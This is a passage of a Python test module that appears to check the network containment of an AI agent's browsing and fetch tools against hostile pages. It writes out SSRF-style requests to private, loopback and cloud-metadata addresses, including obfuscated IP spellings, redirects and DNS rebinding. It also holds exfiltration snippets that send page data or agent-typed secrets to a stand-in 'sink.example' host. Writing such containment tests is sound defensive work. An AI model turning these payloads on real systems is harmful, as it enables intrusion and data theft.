"""Hostile-page behaviour. Every attempt needs three things before it may be called BLOCKED: proof that it ran,
no observed effect, and a POSITIVE CONTROL showing that the same detector sees the effect when it does happen.
"Ran" means the call was really made: a page reports an attempt whose call THREW separately, and that one is
NOT_TESTED (nothing reached any layer under the page, so its absence says nothing about those layers).

  * control='off': the same attempt again with the defences switched off by the harness (drivers.GUARD_JS in the
    container, `undefend_host` on the host). The effect must appear.
  * control='sibling:<id>': the same mechanism aimed at something allowed, in the same run, must be observed. Used
    where a second layer outside the harness's reach also refuses (Chromium itself, the container's proxy).
  * control='unobservable': no positive control is possible here, so the answer is DELIVERED or NOT_TESTED, never
    BLOCKED. control='none' is only for behaviour expected to get through: if it does not, that is an ERROR.

The effect is always something OBSERVED: a request at the local receiver, a dial, a DNS query or a saved download.
"""

from __future__ import annotations

import json
from dataclasses import dataclass, field
from urllib.parse import parse_qs

from .corpus import CANARY_TEXT
from .drivers import Tools
from .model import (
    ERROR,
    SHORT,
    Result,
    containment_observation,
    unobservable_observation,
)

METADATA = '169.254.169.254'
PRIVATE = ['10.0.0.5']


# ------------------------------------------------------------------------------------------------ evidence

class Evidence:
    """A frozen copy of what was observed during one run of one scenario."""

    def __init__(self, tools: Tools, notes: list, outputs: dict):
        net = tools.net
        self.hits, self.dials, self.relay, self.queries = list(net.hits), list(net.dials), list(net.relay), list(net.queries)
        self.notes = list(notes)
        self.outputs = outputs  # drive()'s own observations: name -> value

    def hit(self, path: str, host: str | None = None, **where) -> bool:
        return any(h.path == path and (host is None or h.host == host)
                   and all(getattr(h, k) == v for k, v in where.items()) for h in self.hits)

    def _reports(self, key: str):
        for h in self.hits:
            if h.path == '/ran':
                yield from parse_qs(h.query).get(key, [])

    def ran(self, attempt: str) -> bool:
        return any(attempt in value.split(',') for value in self._reports('ids'))

    def threw(self, attempt: str) -> str:
        """What the page said when the attempt's call threw, or ''."""
        for value in self._reports('threw'):
            for entry in value.split('|'):
                ident, _, why = entry.partition(':')
                if ident == attempt:
                    return why or 'threw'
        return ''

    def sent(self, needle: str) -> bool:
        return any(needle in h.query or needle in h.body for h in self.hits)

    def relayed(self, host: str) -> list[str]:
        return sorted({outcome for h, _port, outcome in self.relay if h == host})


@dataclass
class Attempt:
    id: str
    title: str
    expected: str                 # codes per path, in the scenario's path order
    effect: object                # Evidence -> bool
    ran: object = None            # Evidence -> bool; default: the page reported the attempt id
    control: str = 'off'          # 'off' | 'sibling:<attempt id>' | 'none' (only for attempts expected to get through)
    ideal: tuple = ('B',)
    note: str = ''
    layer: str = ''               # a relay host whose outcomes are recorded as evidence

    def __post_init__(self):
        if self.ran is None:
            self.ran = lambda ev, a=self.id: ev.ran(a)


@dataclass
class Scenario:
    id: str
    group: str
    paths: tuple
    setup: object                 # net -> None (called before every run: resets DNS sequences)
    drive: object                 # async (tools, path, controlled: bool) -> outputs dict
    attempts: list = field(default_factory=list)


def judge(scenario: Scenario, path: str, attempt: Attempt, defended: Evidence, control: Evidence | None) -> Result:
    index = scenario.paths.index(path)
    code = attempt.expected.split()[index]
    effect, attempted = bool(attempt.effect(defended)), bool(attempt.ran(defended))
    control_seen = False
    if attempt.control.startswith('sibling:'):
        sibling = next(a for a in scenario.attempts if a.id == attempt.control.split(':', 1)[1])
        control_seen = bool(sibling.effect(defended))
    elif attempt.control == 'off':
        control_seen = control is not None and bool(attempt.effect(control))
    threw = '' if attempted or effect else defended.threw(attempt.id)
    if attempt.control == 'unobservable':
        observed, why = unobservable_observation(attempted=attempted, effect=effect, threw=bool(threw))
    else:
        observed, why = containment_observation(attempted=attempted, effect=effect, control_seen=control_seen,
                                                threw=bool(threw))
    evidence = {'attempt_ran': attempted or effect, 'effect': effect, 'control': attempt.control}
    if threw:
        evidence['threw_in_page'] = threw
    if attempt.control not in ('none', 'unobservable'):
        evidence['control_observed_effect'] = control_seen
    received = sorted({f'{h.method} {h.scheme}://{h.host} dialed={h.dialed_ip}' + (' websocket-upgrade' if h.websocket else '')
                       for h in defended.hits if h.path == f'/atk/{attempt.id}'})
    if received:
        evidence['receiver_saw'] = received
    if attempt.layer and not effect:
        evidence['host_relay'] = defended.relayed(attempt.layer) or [
            'the host dialer was never called (refused earlier: in the browser, the container, or by the session connect guard)']
    if why:
        evidence['error'] = why
        if 'tool' in defended.outputs:
            evidence['tool'] = defended.outputs['tool']
    if attempt.id in defended.outputs:
        evidence['detail'] = defended.outputs[attempt.id]
    return Result(attempt.id, path, scenario.group, attempt.title, observed, SHORT[code],
                  tuple(SHORT[c] for c in attempt.ideal), attempt.note, evidence)


# ------------------------------------------------------------------------------------------------ page helpers

# What a page says about a call that threw: letters, digits, spaces and dots only, so it fits one query value.
WHY_JS = "String(e&&e.message||e).replace(/[^A-Za-z0-9 .]/g,' ').slice(0,80)"


def script_page(attempts: list[tuple[str, str]], *, extra: str = '', report_ms: int = 1500) -> str:
    """A page that runs each (id, js) and then reports which ones ran and which ones threw (only a call that returned
    counts as run). `/hold` keeps the network busy so that fetch's network-idle wait gives slow attempts time."""
    body = ''.join(f"attempt({json.dumps(i)},()=>{{{js}}});" for i, js in attempts)
    return (f'<!doctype html><title>Hostile</title><body><p>qzcanaryhostile {CANARY_TEXT}</p>{extra}<script>'
            'const RAN=[],THREW=[];function attempt(id,fn){try{const r=fn();if(r&&r.catch)r.catch(()=>{});RAN.push(id)}'
            f"catch(e){{THREW.push(id+':'+{WHY_JS})}}}}"
            f"{body}setTimeout(()=>{{new Image().src='/ran?ids='+RAN.join(',')+'&threw='+encodeURIComponent(THREW.join('|'))}},"
            f"{report_ms});fetch('/hold').catch(()=>{{}});</script></body>")


def socket_js(ident: str, url: str, report: str, *, constructor: str = 'WebSocket') -> str:
    """JavaScript that opens a socket and reports to `report` (…/ran) that it ran, or that the constructor threw.
    `url` is a JavaScript expression."""
    opened = '.opened.catch(()=>{})' if constructor == 'WebSocketStream' else ''
    return (f"try{{new {constructor}({url}){opened};fetch('{report}?ids={ident}').catch(()=>{{}})}}"
            f"catch(e){{fetch('{report}?threw={ident}:'+encodeURIComponent({WHY_JS})).catch(()=>{{}})}};")


def get(url: str) -> str:
    return f"return fetch({json.dumps(url)},{{mode:'no-cors'}})"


def hit(path: str, host: str | None = None):
    return lambda ev: ev.hit(path, host)


async def open_page(tools: Tools, path: str, url: str, *, settle_s: int = 0) -> dict:
    """Open one page on a fetch path or in a session; returns the tool result."""
    if path == 'session':
        async with tools.session(url) as s:
            if settle_s and s.id:
                await s.act({'type': 'wait_for_text', 'text': 'text that never appears', 'timeout_ms': settle_s * 1000})
            return s.result
    result, _ = await tools.fetch(url, render=path == 'browser')
    return result


def drive_open(url: str, *, settle_s: int = 0):
    async def drive(tools, path, controlled):
        result = await open_page(tools, path, url, settle_s=settle_s)
        return {'tool': f"{result.get('status')} {result.get('reason') or ''}".strip()}

    return drive


# ------------------------------------------------------------------------------------------------ 1. addresses

def network_scenario() -> Scenario:
    host = 'net.example'
    literals = [('lo-ip', '127.0.0.1', 'loopback IPv4 literal'), ('lo-name', 'localhost', 'localhost'),
                ('priv-10', '10.0.0.5', 'RFC 1918 10/8 literal'), ('priv-192', '192.168.1.1', 'RFC 1918 192.168 literal'),
                ('metadata', METADATA, 'cloud metadata literal'), ('v6-lo', '[::1]', 'IPv6 loopback literal'),
                ('v6-ula', '[fd00::1]', 'IPv6 unique-local literal'),
                ('v6-mapped', '[::ffff:10.0.0.1]', 'IPv4-mapped IPv6 private literal')]
    names = [('dns-lo', ['127.0.0.1'], 'loopback'), ('dns-priv', ['10.0.0.5'], 'RFC 1918'),
             ('dns-md', [METADATA], 'the metadata address'), ('dns-ula', ['fd00::1'], 'IPv6 unique-local'),
             ('dns-cgnat', ['100.64.0.1'], 'CGNAT 100.64/10'), ('dns-mapped', ['::ffff:127.0.0.1'], 'IPv4-mapped loopback'),
             ('dns-nat64', ['64:ff9b::a00:1'], 'a NAT64 address of 10.0.0.1'),
             ('dns-mixed', ['93.184.216.34', '10.0.0.5'], 'a public AND a private address')]
    redirects = [('redir-ip', 'https://10.0.0.6/atk/redir-ip', '10.0.0.6', 'subresource redirect to a private literal'),
                 ('redir-dns', 'https://redir-target.example/atk/redir-dns', 'redir-target.example',
                  'subresource redirect to a name resolving privately')]

    def setup(net):
        net.host(host)
        net.host('localhost', ['127.0.0.1'])  # only reachable if the product's own refusal is gone
        for name, answers, _ in names:
            net.host(f'{name}.example', answers)
        net.host('redir-target.example', ['10.0.0.8'])
        net.host('redirector.example')
        net.host('rebind.example', ['93.184.216.34'], ['10.0.0.9'])  # public once, private afterwards
        net.serve('rebind.example', '/first', close=True)
        net.serve(host, '/hold', delay=4)
        script = [('public', get('https://public.example/atk/public'))]
        net.host('public.example')
        for ident, address, _ in literals:
            script.append((ident, get(f'https://{address}/atk/{ident}')))
        for name, _, _ in names:
            script.append((name, get(f'https://{name}.example/atk/{name}')))
        for ident, target, _, _ in redirects:
            net.serve('redirector.example', f'/r/{ident}', status=302, headers=(('Location', target),))
            script.append((ident, get(f'https://redirector.example/r/{ident}')))
        script.append(('rebind', ("return fetch('https://rebind.example/first',{mode:'no-cors'})"
                       ".then(()=>new Promise(r=>setTimeout(r,300)))"
                       ".then(()=>fetch('https://rebind.example/atk/rebind',{mode:'no-cors'}))")))
        net.host('dns-shared.example', PRIVATE)
        net.serve(host, '/shared-net.js', f"fetch('https://dns-shared.example/atk/dns-shared',{{mode:'no-cors'}}).catch(()=>{{}});"
                  f"fetch('https://{host}/ran?ids=dns-shared')", ctype='text/javascript')
        script.append(('start-shared-net', "new SharedWorker('/shared-net.js')"))
        net.serve(host, '/page', script_page(script, report_ms=2000))

    attempts = [Attempt('public', 'sanity: page script reaches another PUBLIC host (allowed by design)', 'D D',
                        hit('/atk/public'), control='none', ideal=('D',))]
    for ident, address, title in literals:
        attempts.append(Attempt(ident, f'page request to {title}', 'B B', hit(f'/atk/{ident}'),
                                layer=address.strip('[]')))
    for name, _, what in names:
        attempts.append(Attempt(name, f'page request to a name resolving to {what}', 'B B', hit(f'/atk/{name}'),
                                layer=f'{name}.example'))
    for ident, _, target_host, title in redirects:
        attempts.append(Attempt(ident, title, 'B B', hit(f'/atk/{ident}'), layer=target_host,
                                ran=lambda ev, i=ident: ev.hit(f'/r/{i}')))
    attempts.append(Attempt('dns-shared', 'a SharedWorker request to a name resolving privately', 'B B',
                            hit('/atk/dns-shared'), layer='dns-shared.example'))
    attempts.append(Attempt('rebind', 'DNS rebinding: public answer first, private on the next connection', 'B B',
                            hit('/atk/rebind'), layer='rebind.example',
                            ran=lambda ev: ev.hit('/first') and ev.queries.count('rebind.example') >= 2))
    return Scenario('net', 'containment: private addresses', ('browser', 'session'), setup,
                    drive_open(f'https://{host}/page'), attempts)


def static_scenario() -> Scenario:
    """render=false: Python itself does the requests, including the page's <script src> URLs."""
    targets = [('s-lo', 'http://127.0.0.1/atk/s-lo', 'loopback literal'),
               ('s-localhost', 'http://localhost/atk/s-localhost', 'localhost'),
               ('s-priv', 'http://10.0.0.5/atk/s-priv', 'RFC 1918 literal'),
               ('s-md', f'http://{METADATA}/atk/s-md', 'metadata literal'),
               ('s-v6', 'http://[::1]/atk/s-v6', 'IPv6 loopback literal'),
               ('s-decimal', 'http://2130706433/atk/s-decimal', 'decimal IPv4 spelling of loopback'),
               ('s-hex', 'http://0x7f000001/atk/s-hex', 'hex IPv4 spelling of loopback'),
               ('s-short', 'http://127.1/atk/s-short', 'short IPv4 spelling of loopback'),
               ('s-dns', 'http://s-dns.example/atk/s-dns', 'a name resolving to 10.0.0.5'),
               ('s-mixed', 'http://s-mixed.example/atk/s-mixed', 'a name with a public and a private answer'),
               ('s-redir-ip', 'http://s-hop.example/to-ip', 'a redirect to a private literal'),
               ('s-redir-dns', 'http://s-hop.example/to-dns', 'a redirect to a name resolving privately'),
               ('s-rebind', 'http://s-rebind.example/start', 'DNS rebinding on a redirect back to the same name'),
               ('s-script-src', 'http://s-hop.example/script-page', 'a <script src> pointing at a private address'),
               ('s-script-dns', 'http://s-hop.example/script-dns', 'a <script src> on a name resolving privately'),
               ('s-port', 'http://s-hop.example:8080/atk/s-port', 'a non-standard port')]

    def setup(net):
        for spelling in ('localhost', '2130706433', '0x7f000001', '127.1'):  # as libc would answer them
            net.host(spelling, ['127.0.0.1'])
        net.host('s-dns.example', ['10.0.0.5'])
        net.host('s-mixed.example', ['93.184.216.34', '10.0.0.5'])
        net.host('s-private.example', ['10.0.0.7'])
        net.host('s-rebind.example', ['93.184.216.34'], ['10.0.0.9'])
        net.serve('s-rebind.example', '/start', status=302, close=True, headers=(('Location', '/atk/s-rebind'),))
        net.serve('s-hop.example', '/to-ip', status=302, headers=(('Location', 'http://10.0.0.6/atk/s-redir-ip'),))
        net.serve('s-hop.example', '/to-dns', status=302,
                  headers=(('Location', 'http://s-private.example/atk/s-redir-dns'),))
        page = f'<title>t</title><p>{CANARY_TEXT}</p><script src="{{}}"></script>'
        net.serve('s-hop.example', '/script-page', page.format('http://10.0.0.5/atk/s-script-src'))
        net.serve('s-hop.example', '/script-dns', page.format('http://s-private.example/atk/s-script-dns'))
        net.serve('public-static.example', '/atk/s-public', 'public text')

    async def drive(tools, path, controlled):
        out = {}
        for ident, url, _ in [('s-public', 'http://public-static.example/atk/s-public', ''), *targets]:
            result, _ = await tools.fetch(url, render=False)
            out[ident] = {'status': result.get('status'), 'reason': result.get('reason')}
        return out

    first_hop = {'s-redir-ip': '/to-ip', 's-redir-dns': '/to-dns', 's-rebind': '/start',
                 's-script-src': '/script-page', 's-script-dns': '/script-dns'}
    expect_status = {'ok', 'blocked', 'unavailable'}
    attempts = [Attempt('s-public', 'sanity: static fetch of a public page over plain HTTP (allowed by design)', 'D',
                        hit('/atk/s-public'), control='none', ideal=('D',))]
    for ident, _, title in targets:
        if ident in first_hop:
            ran = lambda ev, p=first_hop[ident]: ev.hit(p)
        else:
            ran = lambda ev, i=ident: ev.outputs.get(i, {}).get('status') in expect_status
        second_layer = ident in {'s-decimal', 's-short'}  # aiohttp itself refuses these spellings as non-canonical
        attempts.append(Attempt(ident, f'static fetch: {title}', 'B', hit(f'/atk/{ident}'), ran=ran,
                                control='sibling:s-public' if second_layer else 'off'))
    return Scenario('static', 'containment: private addresses', ('static',), setup, drive, attempts)


# ------------------------------------------------------------------------------------------------ 2. other egress

METHODS = ('DELETE', 'PUT', 'PATCH')
PAGE_SOCKET_THREW = ("the page's `new WebSocket()` throws inside the page (Patchright's broken mock, R-S40), so no layer "
                     'under the page is exercised; the deny port is covered by the WebSocketStream cases and by '
                     'tests/test_worker_bypass.py with that mock left out')


def egress_scenario() -> Scenario:
    host, ws = 'egress.example', 'ws.example'
    base = f'https://{host}'
    ran_from_worker = lambda ident: f"fetch('{base}/ran?ids={ident}')"
    contexts = ('main', 'iframe', 'worker', 'shared')

    def worker_script(context: str) -> str:
        sends = ''.join(f"fetch('{base}/atk/m-{context}-{m}',{{method:'{m}'}}).catch(()=>{{}});" for m in METHODS)
        return sends + f"setTimeout(()=>{{{ran_from_worker(f'methods-{context}')}}},800);"

    def setup(net):
        net.host(host)
        for name in (ws, 'popup.example', 'plain.example', 'turn.example'):
            net.host(name)
        net.serve(host, '/hold', delay=5)
        js = {'ctype': 'text/javascript'}
        socket_then_report = lambda i, **how: socket_js(i, f"'wss://{ws}/atk/{i}'", f'{base}/ran', **how)
        net.serve(host, '/ws-worker.js', socket_then_report('ws-worker'), **js)
        net.serve(host, '/ws-shared.js', socket_then_report('ws-shared'), **js)
        net.serve(host, '/methods-worker.js', worker_script('worker'), **js)
        net.serve(host, '/methods-shared.js', worker_script('shared'), **js)
        net.serve(host, '/frame-methods', f'<script>{worker_script("iframe")}</script>')
        net.serve(host, '/frame-ws', f"<script>{socket_then_report('ws-iframe')}"
                  f"{socket_then_report('ws-iframe-stream', constructor='WebSocketStream')}</script>")
        net.serve(host, '/service.js', "self.addEventListener('install',e=>e.waitUntil(fetch('/atk/sw-ran')));", **js)
        net.serve(host, '/file.bin', 'inert bytes', ctype='application/octet-stream',
                  headers=(('Content-Disposition', 'attachment; filename="inert.txt"'),))
        net.serve('popup.example', '/atk/popup-request',
                  "<script>fetch('/atk/popup-script').catch(()=>{})</script>")
        blob = socket_then_report('ws-blob')
        script = [
            ('ws-main', f"new WebSocket('wss://{ws}/atk/ws-main')"),
            # WebSocketStream is not patched by Patchright: a main-document socket that really reaches the network stack.
            ('ws-main-stream', f"return new WebSocketStream('wss://{ws}/atk/ws-main-stream').opened"),
            ('ws-blob', f"new Worker(URL.createObjectURL(new Blob([{json.dumps(blob)}])))"),
            ('ws-worker', "new Worker('/ws-worker.js')"),
            ('ws-shared', "new SharedWorker('/ws-shared.js')"),
            ('methods-main', ''.join(f"fetch('/atk/m-main-{m}',{{method:'{m}'}}).catch(()=>{{}});" for m in METHODS)),
            ('methods-xhr', ''.join(f"{{const x=new XMLHttpRequest();x.open('{m}','/atk/m-xhr-{m}');x.send()}}" for m in METHODS)),
            ('start-worker', "new Worker('/methods-worker.js')"),
            ('start-shared', "new SharedWorker('/methods-shared.js')"),
            ('post', "return fetch('/atk/post',{method:'POST',body:'qzpost'})"),
            ('sw', "return navigator.serviceWorker.register('/service.js')"),
            ('popup', "window.open('https://popup.example/atk/popup-request')"),
            ('download', ("const a=document.createElement('a');a.href='/file.bin';a.download='inert.txt';"
                         "document.body.appendChild(a);a.click()")),
            ('port', get(f'https://{host}:8443/atk/port')),
            ('same-443', get(f'https://{host}/atk/same-443')),
            ('http', get('http://plain.example/atk/http')),
        ]
        frames = '<iframe src="/frame-methods" width="10" height="10"></iframe><iframe src="/frame-ws" width="10" height="10"></iframe>'
        net.serve(host, '/page', script_page(script, extra=frames, report_ms=2500))

    ws_effect = lambda ident: lambda ev: ev.hit(f'/atk/{ident}', websocket=True)
    attempts = [Attempt('post', 'page script POST (allowed by design)', 'D D', hit('/atk/post'), control='none', ideal=('D',),
                        note='documented: "Page scripts send POSTs"'),
                Attempt('same-443', 'sanity: page GET on port 443 (control for port and scheme)', 'D D',
                        hit('/atk/same-443'), control='none', ideal=('D',))]
    for ident, where, code, note in (
            ('ws-main', 'the page', 'N N', PAGE_SOCKET_THREW), ('ws-main-stream', 'the page (WebSocketStream)', 'B B', ''),
            ('ws-iframe', 'an iframe', 'N N', PAGE_SOCKET_THREW),
            ('ws-iframe-stream', 'an iframe (WebSocketStream)', 'B B', ''), ('ws-blob', 'a blob: worker', 'B B', ''),
            ('ws-worker', 'a dedicated worker', 'B B', ''), ('ws-shared', 'a shared worker', 'B B', '')):
        attempts.append(Attempt(ident, f'WebSocket opened by {where}', code, ws_effect(ident), note=note,
                                ideal=() if code == 'N N' else ('B',),
                                control='unobservable' if code == 'N N' else 'off'))
    for context in contexts + ('xhr',):
        ran_id = {'main': 'methods-main', 'xhr': 'methods-xhr'}.get(context, f'methods-{context}')
        label = {'main': 'page fetch', 'xhr': 'page XHR', 'iframe': 'iframe', 'worker': 'dedicated worker',
                 'shared': 'shared worker'}[context]
        for method in METHODS:
            ident = f'm-{context}-{method}'
            attempts.append(Attempt(ident, f'{method} from {label}', 'B B',
                                    lambda ev, i=ident, m=method: ev.hit(f'/atk/{i}', method=m),
                                    ran=lambda ev, r=ran_id: ev.ran(r)))
    attempts += [
        Attempt('sw', 'service worker installs and runs', 'B B', hit('/atk/sw-ran')),
        Attempt('popup-noclick', 'popup opened without a user gesture', 'N N', hit('/atk/popup-request'),
                ran=lambda ev: ev.ran('popup'), control='unobservable', ideal=(),
                note='Chromium opens nothing without a gesture even with defences off; see sn-popup for a clicked popup'),
        Attempt('download', 'a download is saved by the browser', 'B B',
                lambda ev: any(n.startswith('EVAL download-saved') for n in ev.notes), ran=lambda ev: ev.ran('download')),
        Attempt('port', 'request to a non-443 port', 'B B', hit('/atk/port'), control='sibling:same-443'),
        Attempt('http', 'cleartext http:// request from an https page', 'B B', hit('/atk/http'),
                control='sibling:same-443', note='mixed-content rules in Chromium also apply'),
    ]
    return Scenario('egress', 'containment: other egress and browser features', ('browser', 'session'), setup,
                    drive_open(f'{base}/page'), attempts)


def webrtc_scenario() -> Scenario:
    host = 'rtc.example'

    def peer(url: str) -> str:
        return (f"const pc=new RTCPeerConnection({{iceServers:[{{urls:'{url}',username:'u',credential:'inert'}}]}});"
                "pc.createDataChannel('d');return pc.createOffer().then(o=>pc.setLocalDescription(o))")

    def setup(net):
        net.host(host)
        net.host('turn.example')
        net.host('turn-private.example', ['10.0.0.7'])
        net.serve(host, '/hold', delay=6)
        net.serve(host, '/page', script_page([('rtc-public', peer('turns:turn.example:443?transport=tcp')),
                                              ('rtc-private', peer('turns:turn-private.example:443?transport=tcp'))],
                                             report_ms=3000))

    why = ('nothing was attempted even with defences off (the container has no network interface), so this harness '
           'cannot show what WebRTC would do with TURN over TCP')
    attempts = [
        Attempt('rtc-public', 'WebRTC TURN/TCP towards a page-chosen public host', 'N N',
                lambda ev: ('turn.example', 443, 'dialed') in ev.relay, control='unobservable', ideal=(), note=why),
        Attempt('rtc-private', 'WebRTC TURN/TCP towards a name resolving privately', 'N N',
                lambda ev: any(ip == '10.0.0.7' for ip, _ in ev.dials), control='unobservable', ideal=(), note=why,
                layer='turn-private.example'),
    ]
    return Scenario('webrtc', 'containment: other egress and browser features', ('browser', 'session'), setup,
                    drive_open(f'https://{host}/page'), attempts)


# ------------------------------------------------------------------------------------------------ 3. what IS allowed

def exfil_scenario() -> Scenario:
    host, sink = 'exfil.example', 'sink.example'
    to = lambda ident: f'https://{sink}/atk/{ident}'

    def carried(ident: str):
        return lambda ev: any(h.path == f'/atk/{ident}' and h.host == sink and ('qzpagedata' in h.query + h.body)
                              for h in ev.hits)

    def setup(net):
        net.host(host)
        net.host(sink)
        net.serve(host, '/hold', delay=4)
        script = [
            ('x-get', get(to('x-get') + '?d=qzpagedata')),
            ('x-post', f"return fetch('{to('x-post')}',{{method:'POST',mode:'no-cors',body:'qzpagedata'}})"),
            ('x-beacon', f"navigator.sendBeacon('{to('x-beacon')}','qzpagedata')"),
            ('x-img', f"new Image().src='{to('x-img')}?d=qzpagedata'"),
            ('x-iframe', f"const f=document.createElement('iframe');f.src='{to('x-iframe')}?d=qzpagedata';document.body.appendChild(f)"),
            ('x-form-frame', ("const f=document.createElement('iframe');f.name='sinkframe';document.body.appendChild(f);"
                             f"const m=document.createElement('form');m.method='post';m.action='{to('x-form-frame')}';m.target='sinkframe';"
                             "m.innerHTML='<input name=d value=qzpagedata>';document.body.appendChild(m);m.submit()")),
            ('x-link-ping', (f"const a=document.createElement('a');a.href='#x';a.ping='{to('x-link-ping')}?d=qzpagedata';"
                            "document.body.appendChild(a);a.click()")),
            ('x-dns', get('https://qzpagedatalabel.leak.example/')),
        ]
        net.serve(host, '/page', script_page(script, report_ms=2500))

    allowed = [('x-get', 'GET with page data'), ('x-post', 'POST with page data'), ('x-img', 'image URL'), ('x-iframe', 'cross-site iframe URL'), ('x-form-frame', 'form POST into a cross-site iframe')]
    note = 'documented: no read-only guarantee; page scripts can send data to any public host'
    attempts = [Attempt(i, f'page script sends data to another public host: {t}', 'D D', carried(i), control='none', note=note)
                for i, t in allowed]
    attempts += [
        Attempt('x-beacon', 'sendBeacon POST to another host', 'D B', carried('x-beacon'), control='sibling:x-get',
                note=note),
        Attempt('x-link-ping', '<a ping> hyperlink-auditing POST to another host', 'D B', hit('/atk/x-link-ping', sink),
                control='sibling:x-get', note=note),
        Attempt('x-dns', 'data leaves in a DNS name the page chooses (the host looks it up)', 'D D',
                lambda ev: 'qzpagedatalabel.leak.example' in ev.queries, control='none', note=note),
    ]
    return Scenario('exfil', 'allowed: data leaving to public hosts', ('browser', 'session'), setup,
                    drive_open(f'https://{host}/page'), attempts)


def agent_url_scenario() -> Scenario:
    host = 'agent-sink.example'

    def setup(net):
        net.host(host)
        net.serve(host, '/c', f'<title>t</title><p>qzcanaryagent {CANARY_TEXT}</p>')
        net.serve(host, '/search', f'<title>t</title><p>{CANARY_TEXT}</p>')
        net.serve(host, '/form', f'<title>f</title><p>{CANARY_TEXT}</p><form action="/search" method="get">'
                  '<label>Search <input name="q" type="search"></label><button>Search</button></form>')

    async def drive(tools, path, controlled):
        scheme = 'http' if path == 'static' else 'https'
        result = await open_page(tools, path, f'{scheme}://{host}/c?d=qzagentsecret')
        if path == 'session':
            async with tools.session(f'https://{host}/form') as s:
                await s.act({'type': 'type', 'ref': s.ref('"Search" '), 'text': 'qztypedsecret', 'submit': True})
        return {'tool': str(result.get('status'))}

    ran = lambda ev: 'tool' in ev.outputs
    attempts = [Attempt('a-url', 'a URL the AGENT asks for (with data in it) reaches that public host', 'D D D',
                        lambda ev: ev.sent('d=qzagentsecret'), ran=ran, control='none',
                        note='documented: "It does not control what the agent sends"'),
                Attempt('a-typed', 'text the agent types into a search box leaves with the GET', '- - D',
                        lambda ev: ev.sent('q=qztypedsecret'), ran=ran, control='none', note='documented: R-S1, R-S7')]
    return Scenario('agent-url', 'allowed: data leaving to public hosts', ('static', 'browser', 'session'), setup, drive,
                    attempts)


def static_beacon_scenario() -> Scenario:
    host = 'beacon.example'

    def setup(net):
        net.serve(host, '/page', f'<title>t</title><p>{CANARY_TEXT}</p><script src="http://tracker.example/atk/s-beacon?v=qzpagedata"></script>')
        net.host('tracker.example')

    async def drive(tools, path, controlled):
        await tools.fetch(f'http://{host}/page', render=False)
        return {}

    return Scenario('static-beacon', 'allowed: data leaving to public hosts', ('static',), setup, drive, [
        Attempt('s-beacon', 'render=false still requests page-chosen <script src> URLs (passive screening)', 'D',
                hit('/atk/s-beacon', 'tracker.example'), ran=lambda ev: ev.hit('/page'), control='none',
                note='a host-side GET to a URL the page chose, although no JavaScript runs')])


# ------------------------------------------------------------------------------------------------ 4. navigation

NAVIGATIONS = (
    # id, title, kind, destination, expected(browser), ideal, control
    ('n-js', 'page script navigates the main frame to another site', 'script', 'https://elsewhere.example/atk/n-js', 'D', ('D',), 'none'),
    ('n-meta', 'meta refresh to another site', 'meta', 'https://elsewhere.example/atk/n-meta', 'D', ('D',), 'none'),
    ('n-form', 'auto-submitted POST form to another site', 'form', 'https://elsewhere.example/atk/n-form', 'D', ('B',), 'none'),
    ('n-302-ip', '302 to a private literal', '302', 'https://10.0.0.5/atk/n-302-ip', 'B', ('B',), 'off'),
    ('n-302-md', '302 to the metadata address', '302', f'https://{METADATA}/atk/n-302-md', 'B', ('B',), 'off'),
    ('n-302-dns', '302 to a name resolving privately', '302', 'https://nav-private.example/atk/n-302-dns', 'B', ('B',), 'off'),
    ('n-js-dns', 'script navigation to a name resolving privately', 'script', 'https://nav-private.example/atk/n-js-dns', 'B', ('B',), 'off'),
    ('n-302-http', '302 to cleartext http', '302', 'http://elsewhere.example/atk/n-302-http', 'B', ('B',), 'sibling:n-js'),
    ('n-302-port', '302 to port 8443', '302', 'https://elsewhere.example:8443/atk/n-302-port', 'B', ('B',), 'sibling:n-js'),
)


def navigation_scenario() -> Scenario:
    def setup(net):
        net.host('nav.example')
        net.host('elsewhere.example')
        net.host('nav-private.example', ['10.0.0.8'])
        for ident, _, kind, target, *_ in NAVIGATIONS:
            if kind == '302':
                net.serve('nav.example', f'/{ident}', status=302, headers=(('Location', target),))
                continue
            move = {'script': f"<script>location.href='{target}'</script>",
                    'meta': f'<meta http-equiv="refresh" content="0;url={target}">',
                    'form': f'<form method="post" action="{target}"><input name="d" value="qzpagedata"></form>'
                            '<script>document.forms[0].submit()</script>'}[kind]
            net.serve('nav.example', f'/{ident}', f'<title>t</title><p>{CANARY_TEXT}</p>{move}')
            net.serve('elsewhere.example', f'/atk/{ident}', f'<title>other</title><p>{CANARY_TEXT}</p>')

    async def drive(tools, path, controlled):
        out = {}
        for ident, *_ in NAVIGATIONS:
            result, _ = await tools.fetch(f'https://nav.example/{ident}', render=True)
            out[ident] = {'status': result.get('status'), 'source_url': result.get('source_url')}
        return out

    attempts = [Attempt(ident, f'fetch: {title}', code, hit(f'/atk/{ident}'), ran=lambda ev, i=ident: ev.hit(f'/{i}'),
                        control=control, ideal=ideal,
                        note='fetch has no site rule: the page may move to any public host' if code == 'D' else '')
                for ident, title, _, _, code, ideal, control in NAVIGATIONS]
    return Scenario('nav-fetch', 'containment: redirects and navigation', ('browser',), setup, drive, attempts)


SESSION_NAV = (
    # id, title, page body, action needle (None: nothing to click), destination, expected, ideal
    ('sn-same', 'same-site link (control)', '<a href="https://app.shopsite.example/atk/sn-same">Next page</a>', 'Next page', 'app.shopsite.example', 'D', ('D',)),
    ('sn-link', 'link to another site', '<a href="https://elsewhere.example/atk/sn-link">Next page</a>', 'Next page', 'elsewhere.example', 'B', ('B',)),
    ('sn-script', 'button whose script leaves the site', '<button onclick="location.href=\'https://elsewhere.example/atk/sn-script\'">Next page</button>', 'Next page', 'elsewhere.example', 'B', ('B',)),
    ('sn-meta', 'meta refresh off the site', '<meta http-equiv="refresh" content="1;url=https://elsewhere.example/atk/sn-meta">', None, 'elsewhere.example', 'B', ('B',)),
    ('sn-timer', 'timer navigates off the site', '<script>setTimeout(()=>location.href="https://elsewhere.example/atk/sn-timer",800)</script>', None, 'elsewhere.example', 'B', ('B',)),
    ('sn-formget', 'GET form to another site', '<form action="https://elsewhere.example/atk/sn-formget"><button>Next page</button></form>', 'Next page', 'elsewhere.example', 'B', ('B',)),
    ('sn-popup', 'clicked window.open to another site: the popup request', '<button onclick="window.open(\'https://elsewhere.example/atk/sn-popup\')">Next page</button>', 'Next page', 'elsewhere.example', 'B', ('B',)),
    ('sn-302', 'same-site link that 302s to another site', '<a href="/go">Next page</a>', 'Next page', 'elsewhere.example', 'B', ('B',)),
